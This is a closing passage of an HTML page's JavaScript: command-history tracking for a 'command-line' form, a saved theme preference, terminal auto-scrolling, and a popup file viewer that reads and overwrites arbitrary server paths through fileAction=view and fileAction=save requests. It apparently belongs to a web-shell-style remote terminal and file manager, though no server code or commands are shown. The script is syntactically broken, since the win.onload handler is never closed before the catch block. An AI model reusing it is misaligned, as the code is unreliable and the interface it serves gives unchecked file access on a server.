document.querySelector('.command-line form').addEventListener('submit',
function() {
commandCount++;
const cmd = document.getElementById('commandInput').value;
if (cmd.trim()) {
commandHistory.push(cmd);
if (commandHistory.length > 100) {
commandHistory.shift();
}
}
});

// Auto-save theme preference
if (localStorage.getItem('theme') === 'light') {
toggleTheme();
}

// Save theme preference on change
const originalToggleTheme = toggleTheme;
toggleTheme = function() {
originalToggleTheme();
localStorage.setItem('theme', isLightTheme ? 'light' : 'dark');
};

// Enhanced file viewer function
function viewFile(filePath) {
try {
if (!filePath) {
throw new Error('File path is required');
}

const win = window.open('', '_blank', 'width=800,height=600');
if (!win) {
throw new Error('Failed to open popup window. Please allow popups for this site.');
}

const doc = win.document;
doc.open();
doc.write('<html><head><title>File Viewer</title></head>');
doc.write('<body style="margin:0;font-family:monospace;background:#1a1a1a;color:#00ff00;">');
doc.write('<div style="padding:10px;">');
doc.write('<h2>' + escapeHtml(filePath) + '</h2>');
doc.write('<textarea id="fileContent" style="width:100%;height:400px;background:#000;color:#00ff00;border:1px solid #00ff00;">Loading...</textarea>');
doc.write('<br><br>');
doc.write('<button id="saveBtn" style="background:#00ff00;color:#1a1a1a;border:none;padding:10px;border-radius:4px;">Save</button>');
doc.write('<button id="closeBtn" style="background:#ff4444;color:#1a1a1a;border:none;padding:10px;border-radius:4px;margin-left:10px;">Close</button>');
doc.write('</div>');
doc.write('</body></html>');
    doc.close();

    win.onload = function() {
fetch('?fileAction=view&filePath=' + encodeURIComponent(filePath))
.then(response => {
if (!response.ok) {
throw new Error('Failed to load file: ' + response.statusText);
}
return response.text();
})
.then(content => {
const textarea = win.document.getElementById('fileContent');
if (textarea) {
textarea.value = content;
}
})
.catch(error => {
const textarea = win.document.getElementById('fileContent');
if (textarea) {
textarea.value = 'Error: ' + error.message;
}
});

    win.document.getElementById('saveBtn').onclick = function() {
try {
const content = win.document.getElementById('fileContent').value;
const form = win.document.createElement('form');
form.method = 'POST';

const hidden1 = win.document.createElement('input');
hidden1.type = 'hidden';
hidden1.name = 'fileAction';
hidden1.value = 'save';

const hidden2 = win.document.createElement('input');
hidden2.type = 'hidden';
hidden2.name = 'filePath';
hidden2.value = filePath;

const hidden3 = win.document.createElement('input');
hidden3.type = 'hidden';
hidden3.name = 'fileContent';
hidden3.value = encodeURIComponent(content);

form.appendChild(hidden1);
form.appendChild(hidden2);
form.appendChild(hidden3);
win.document.body.appendChild(form);
form.submit();
} catch (error) {
alert('Error saving file: ' + error.message);
}
};

    win.document.getElementById('closeBtn').onclick = function() {
win.close();
};

} catch (error) {
alert('Error opening file viewer: ' + error.message);
}
}

// HTML escaping utility
function escapeHtml(text) {
const div = document.createElement('div');
div.textContent = text;
return div.innerHTML;
}

// Auto-scroll terminal to bottom
const terminal = document.getElementById('terminal');
if (terminal) {
terminal.scrollTop = terminal.scrollHeight;
}
</script>
</body>

</html>